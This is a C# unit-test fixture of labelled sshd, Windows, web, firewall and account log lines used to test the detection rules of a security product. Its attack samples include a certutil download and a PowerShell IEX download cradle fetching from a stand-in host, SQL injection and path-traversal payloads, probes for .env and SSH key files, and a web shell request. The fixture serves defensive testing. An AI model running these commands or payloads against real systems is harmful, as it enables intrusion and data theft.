using System.Globalization;

namespace Secuvara.UnitTests.Detection;

/// <param name="Name">What happens.</param>
/// <param name="Rule">The rule that should report it, or null when nothing bad happens.</param>
/// <param name="Log">Which program wrote the lines.</param>
/// <param name="Lines">The lines and when they were written, in seconds.</param>
internal sealed record LabelledLog(string Name, string? Rule, LogKind Log, IReadOnlyList<(int Second, string Text)> Lines);

internal enum LogKind
{
    Sshd,
    Windows,
    Combined,
    Firewall,
    Accounts,
}

/// <summary>
/// Log lines in the format that the real programs write, with what they mean. The attacks are
/// written the way common tools send them, not the way the rules look for them. Addresses and
/// names are made up.
/// </summary>
internal static class LabelledLogs
{
    public static readonly DateTimeOffset Start = new(2026, 1, 1, 12, 0, 0, TimeSpan.Zero);

    private const string Attacker = "203.0.113.7";
    private const string Visitor = "198.51.100.4";
    private const string Firefox = "Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0";

    public static IReadOnlyList<LabelledLog> All { get; } =
    [
        // Password attacks
        Ssh("hydra against one account", "AUTH-001", Repeat(40, 1, i => Failed("root", i))),
        Ssh("slow attempts, three a minute", "AUTH-001", Repeat(30, 20, i => Failed("root", i))),
        Ssh("one password against many accounts", "AUTH-002", Repeat(12, 5, i => Failed($"invalid user user{i}", i))),
        Ssh("many accounts, two a minute", "AUTH-002", Repeat(16, 30, i => Failed($"invalid user user{i}", i))),
        Ssh("a guessed password", "AUTH-003",
            [.. Repeat(15, 2, i => Failed("deploy", i)), (31, $"Accepted password for deploy from {Attacker} port 52000 ssh2")]),
        Ssh("keyboard-interactive guessing", "AUTH-001",
            Repeat(20, 2, i => $"Failed keyboard-interactive/pam for root from {Attacker} port {50000 + i} ssh2")),
        Windows("RDP guessing of one account", "AUTH-001", Repeat(20, 3, _ => Logon(4625, "Administrator", "10", Attacker))),
        Windows("SMB guessing of one account", "AUTH-001", Repeat(20, 1, _ => Logon(4625, "Administrator", "3", Attacker))),
        Windows("RDP attempts without a recorded address", "AUTH-001", Repeat(20, 3, _ => Logon(4625, "admin", "3", "-"))),
        Windows("password spraying in a domain", "AUTH-002", Repeat(12, 4, i => Logon(4625, $"user{i}", "3", Attacker))),
        Windows("a guessed RDP password", "AUTH-003",
            [.. Repeat(12, 3, _ => Logon(4625, "anna", "10", Attacker)), (40, Logon(4624, "anna", "10", Attacker))]),
        Windows("a login from a place never seen before", "AUTH-004",
            [.. Repeat(3, 3600, _ => Logon(4624, "cathy", "10", Visitor)), (20000, Logon(4624, "cathy", "10", Attacker))]),
        Windows("the security log is cleared", "SELF-002", [(0, LogCleared)]),
        Windows("certutil used to download a payload", "HOST-007",
            [(0, Command(@"C:\Windows\System32\certutil.exe", "certutil -urlcache -split -f http://203.0.113.7/a.exe a.exe"))]),
        Windows("a PowerShell download cradle", "HOST-008",
            [(0, Script("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')"))]),

        // Scanners
        Web("nikto", "WEB-001", [(0, Get("/", 200, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"))]),
        Web("sqlmap", "WEB-001", [(0, Get("/item?id=1", 200, "sqlmap/1.8.4#stable (https://sqlmap.org)"))]),
        Web("nmap scripts", "WEB-001",
            [(0, Get("/", 200, "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"))]),
        Web("nuclei", "WEB-001", [(0, Get("/", 200, "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"))]),
        Web("wpscan", "WEB-001", [(0, Get("/wp-login.php", 404, "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)"))]),
        Web("gobuster under its own name", "WEB-001", [(0, Get("/admin", 404, "gobuster/3.6"))]),
        Web("a word list with the name of a browser", "WEB-002", Repeat(200, 0, i => Get($"/word{i}", 404), perSecond: 20)),
        Web("a slow word list, twelve a minute", "WEB-002", Repeat(80, 5, i => Get($"/word{i}", 404))),
        Web("a word list against a site that forbids", "WEB-002", Repeat(60, 1, i => Get($"/word{i}/", 403))),

        // SQL injection
        Injection("UNION with NULL", "/item?id=-1%20UNION%20ALL%20SELECT%20NULL%2CNULL%2CNULL--%20-"),
        Injection("UNION with plus signs", "/item?id=1+union+select+user,password+from+users"),
        Injection("UNION with comments for spaces", "/item?id=1/**/UNION/**/SELECT/**/1,2,3"),
        Injection("UNION encoded twice", "/item?id=1%2520UNION%2520SELECT%25201%252C2"),
        Injection("always true with quotes", "/login?user=admin%27%20OR%20%271%27%3D%271"),
        Injection("always true with a comment", "/login?user=%27%20or%201=1--"),
        Injection("sqlmap, boolean", "/item?id=1%20AND%204521%3D4521"),
        Injection("sqlmap, boolean in a string", "/item?id=1%27%20AND%204521%3D4521%20AND%20%27a%27%3D%27a"),
        Injection("sqlmap, time in MySQL", "/item?id=1%20AND%20%28SELECT%204521%20FROM%20%28SELECT%28SLEEP%285%29%29%29x%29"),
        Injection("sqlmap, time in PostgreSQL", "/item?id=1%3BSELECT%20PG_SLEEP%285%29--"),
        Injection("sqlmap, time in SQL Server", "/item?id=1%3BWAITFOR%20DELAY%20%270%3A0%3A5%27--"),
        Injection("sqlmap, error in MySQL", "/item?id=1%20AND%20EXTRACTVALUE%284521%2CCONCAT%280x5c%2C0x71%29%29"),
        Injection("finding the number of columns", "/item?id=1%27%20ORDER%20BY%2010--%20-"),
        Injection("a single quote to cause an error", "/item?id=1%27"),
        Injection("a stacked query", "/item?id=1;DROP%20TABLE%20users"),
        Injection("reading the schema", "/item?id=1%20and%20(select%20count(*)%20from%20information_schema.tables)>0"),

        // Files outside the website
        Traversal("steps in a parameter", "/download?file=../../../../etc/passwd"),
        Traversal("encoded steps in the path", "/static/%2e%2e/%2e%2e/%2e%2e/etc/passwd"),
        Traversal("steps encoded twice", "/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd"),
        Traversal("invalid UTF-8", "/scripts/..%c0%af..%c0%afwindows/win.ini"),
        Traversal("backslashes", @"/download?file=..\..\..\windows\win.ini"),
        Traversal("a full path", "/view?page=/etc/passwd"),
        Traversal("a filter that removes steps once", "/download?file=....//....//....//etc/passwd"),
        Traversal("PHP filter", "/view?page=php://filter/convert.base64-encode/resource=index.php"),

        // Published secrets
        Web("a published .env", "WEB-005", [(0, Get("/.env", 200))]),
        Web("a published Git directory", "WEB-005", [(0, Get("/.git/config", 200))]),
        Web("a backup of the WordPress configuration", "WEB-005", [(0, Get("/wp-config.php.bak", 200))]),
        Web("a published key", "WEB-005", [(0, Get("/.ssh/id_rsa", 200))]),
        Web("a published AWS profile", "WEB-005", [(0, Get("/.aws/credentials", 200))]),

        Web("a web shell in the uploads of WordPress", "WEB-006", [(0, Get("/wp-content/uploads/2026/01/x.php?c=id", 200))]),

        // Port scans
        Firewall("nmap, as far as ufw logs it", "SCAN-001", Repeat(10, 0, i => Refused(Attacker, 20 + i))),
        Firewall("nmap without SYN", "SCAN-001", Repeat(20, 0, i => Refused(Attacker, 20 + i, "FIN PSH"))),
        Firewall("a scan of services over UDP", "SCAN-001", Repeat(20, 1, i => Refused(Attacker, 100 + i, protocol: "UDP"))),
        Firewall("a very slow scan", "SCAN-001", Repeat(20, 120, i => Refused(Attacker, 20 + i))),

        // Changes on the machine
        Accounts("a new administrator on Linux", "HOST-001", [(0, "add 'mallory' to group 'sudo'")]),
        Accounts("a second root", "HOST-001", [(0, "new user: name=toor, UID=0, GID=0, home=/root, shell=/bin/sh, from=none")]),
        Windows("a new administrator on Windows", "HOST-001", [(0, NewAdministrator)]),

        // Ordinary days
        Firewall("background noise of the internet", null,
            Repeat(200, 5, i => Refused($"198.51.100.{i % 100}", i % 2 == 0 ? 23 : 445))),
        Firewall("late answers of websites", null, Repeat(100, 1, i => Refused(Visitor, 40000 + i, "ACK FIN"))),
        Firewall("late answers of a name server", null, Repeat(100, 1, i => Refused(Visitor, 40000 + i, protocol: "UDP", from: 53))),
        Accounts("a new employee", null,
            [(0, "new user: name=carla, UID=1005, GID=1005, home=/home/carla, shell=/bin/bash, from=/dev/pts/0"), (1, "add 'carla' to group 'office'")]),
        Web("an upload form", null, [(0, Get("/upload.php", 200, ip: Visitor)), (5, Get("/uploads/photo.jpg", 200, ip: Visitor))]),
        Ssh("a forgotten password", null,
            [.. Repeat(3, 10, i => Failed("anna", i, Visitor)), (40, $"Accepted password for anna from {Visitor} port 50010 ssh2")]),
        Ssh("one mistake an hour", null, Repeat(24, 3600, i => Failed("anna", i, Visitor))),
        Ssh("a backup that logs in every minute", null,
            Repeat(60, 60, i => $"Accepted publickey for backup from {Visitor} port {50000 + i} ssh2: ED25519 SHA256:abc")),
        Ssh("an office where eight people arrive", null,
            Repeat(8, 30, i => $"Accepted password for user{i} from {Visitor} port {50000 + i} ssh2")),
        Windows("a forgotten password on Windows", null,
            [.. Repeat(4, 5, _ => Logon(4625, "anna", "10", Visitor)), (30, Logon(4624, "anna", "10", Visitor))]),
        Windows("a file server at work", null, Repeat(300, 1, i => Logon(4624, $"user{i % 30}", "3", $"198.51.100.{i % 30}"))),
        Windows("an administrator checks a file hash", null,
            [(0, Command(@"C:\Windows\System32\certutil.exe", "certutil -hashfile C:\\reports\\q4.pdf SHA256"))]),
        Windows("a maintenance script that cleans old logs", null,
            [(0, Script("Get-ChildItem C:\\Logs | Where-Object LastWriteTime -lt (Get-Date).AddDays(-30) | Remove-Item"))]),
        Web("somebody reads a site", null, Repeat(100, 3, i => Get($"/articles/{i}?utm_source=newsletter", 200, ip: Visitor))),
        Web("a page with a few broken pictures", null, Repeat(12, 0, i => Get($"/images/old-{i}.png", 404, ip: Visitor))),
        Web("one missing icon on every page", null, Repeat(200, 2, _ => Get("/apple-touch-icon.png", 404, ip: Visitor))),
        Web("a search engine on an old site", null,
            Repeat(60, 30, i => Get($"/old/{i}", 404, "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", Visitor))),
        Web("monitoring", null, Repeat(200, 10, _ => Get("/health", 200, "Uptime-Kuma/1.23.13", Visitor))),
        Web("a search for union jobs", null, [(0, Get("/search?q=trade+union+select+committee", 200, ip: Visitor))]),
        Web("a search with an apostrophe", null, [(0, Get("/search?q=O%27Reilly+or+Manning", 200, ip: Visitor))]),
        Web("a question about SQL", null, [(0, Get("/questions?title=how+to+drop+a+table+in+sql", 200, ip: Visitor))]),
        Web("a relative way back", null, [(0, Get("/login?returnUrl=../account", 200, ip: Visitor))]),
        Web("a blocked look for .env", null, [(0, Get("/.env", 404))]),
        Web("a published template", null, [(0, Get("/.env.example", 200, ip: Visitor))]),
        Web("a certificate request", null, [(0, Get("/.well-known/acme-challenge/abc", 200, "Let's Encrypt validation server", Visitor))]),
        Web("filters with numbers", null, [(0, Get("/shop?size=1&and=2&price=10-20&sort=price%20asc", 200, ip: Visitor))]),
    ];

    private const string NewAdministrator = """
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <EventID>4732</EventID><TimeCreated SystemTime="2026-01-01T12:00:00.0000000Z" /><EventRecordID>1</EventRecordID>
          </System>
          <EventData>
            <Data Name="MemberSid">S-1-5-21-1-2-3-1005</Data><Data Name="TargetSid">S-1-5-32-544</Data>
            <Data Name="SubjectUserName">anna</Data>
          </EventData>
        </Event>
        """;

    private const string LogCleared = """
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <Provider Name="Microsoft-Windows-Eventlog" /><EventID>1102</EventID>
            <TimeCreated SystemTime="2026-01-01T12:00:00.0000000Z" /><EventRecordID>1</EventRecordID>
            <Channel>Security</Channel><Computer>server-1</Computer>
          </System>
          <UserData>
            <LogFileCleared xmlns="http://manifests.microsoft.com/win/2004/08/windows/eventlog">
              <SubjectUserName>anna</SubjectUserName>
            </LogFileCleared>
          </UserData>
        </Event>
        """;

    private static LabelledLog Ssh(string name, string? rule, IReadOnlyList<(int, string)> lines) =>
        new(name, rule, LogKind.Sshd, lines);

    private static LabelledLog Windows(string name, string? rule, IReadOnlyList<(int, string)> lines) =>
        new(name, rule, LogKind.Windows, lines);

    private static string Command(string program, string commandLine) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <Provider Name="Microsoft-Windows-Security-Auditing" /><EventID>4688</EventID>
            <TimeCreated SystemTime="2026-01-01T12:00:00.0000000Z" /><EventRecordID>1</EventRecordID>
            <Computer>server-1</Computer>
          </System>
          <EventData>
            <Data Name="NewProcessName">{program}</Data><Data Name="SubjectUserName">alice</Data>
            <Data Name="CommandLine">{commandLine}</Data>
          </EventData>
        </Event>
        """;

    private static string Script(string text) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <Provider Name="Microsoft-Windows-PowerShell" /><EventID>4104</EventID>
            <TimeCreated SystemTime="2026-01-01T12:00:00.0000000Z" /><EventRecordID>1</EventRecordID>
            <Computer>server-1</Computer>
          </System>
          <EventData>
            <Data Name="ScriptBlockText">{text}</Data><Data Name="Path"></Data>
          </EventData>
        </Event>
        """;

    private static LabelledLog Firewall(string name, string? rule, IReadOnlyList<(int, string)> lines) =>
        new(name, rule, LogKind.Firewall, lines);

    private static LabelledLog Accounts(string name, string? rule, IReadOnlyList<(int, string)> lines) =>
        new(name, rule, LogKind.Accounts, lines);

    private static string Refused(string source, int port, string flags = "SYN", string protocol = "TCP", int from = 50000) =>
        $"[UFW BLOCK] IN=eth0 OUT= SRC={source} DST=10.0.0.5 LEN=60 PROTO={protocol} SPT={from} DPT={port} "
        + (protocol == "TCP" ? $"WINDOW=1024 RES=0x00 {flags} URGP=0" : "LEN=8");

    private static LabelledLog Web(string name, string? rule, IReadOnlyList<(int, string)> lines) =>
        new(name, rule, LogKind.Combined, lines);

    private static LabelledLog Injection(string name, string target) => Web(name, "WEB-003", [(0, Get(target, 200))]);

    private static LabelledLog Traversal(string name, string target) => Web(name, "WEB-004", [(0, Get(target, 404))]);

    private static (int, string)[] Repeat(int count, int seconds, Func<int, string> line, int perSecond = 1) =>
        [.. Enumerable.Range(0, count).Select(i => (seconds > 0 ? i * seconds : i / perSecond, line(i)))];

    private static string Failed(string user, int i, string ip = Attacker) =>
        $"Failed password for {user} from {ip} port {50000 + i} ssh2";

    private static string Get(string target, int status, string userAgent = Firefox, string ip = Attacker) =>
        string.Create(
            CultureInfo.InvariantCulture,
            $"{ip} - - [01/Jan/2026:12:00:00 +0000] \"GET {target.Replace(@"\", @"\\", StringComparison.Ordinal)} HTTP/1.1\" {status} 512 \"-\" \"{userAgent}\"");

    private static string Logon(int id, string user, string logonType, string ip) => $"""
        <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
          <System>
            <Provider Name="Microsoft-Windows-Security-Auditing" /><EventID>{id}</EventID>
            <TimeCreated SystemTime="2026-01-01T12:00:00.0000000Z" /><EventRecordID>1</EventRecordID>
            <Computer>server-1</Computer>
          </System>
          <EventData>
            <Data Name="TargetUserName">{user}</Data><Data Name="LogonType">{logonType}</Data>
            <Data Name="IpAddress">{ip}</Data>
          </EventData>
        </Event>
        """;
}
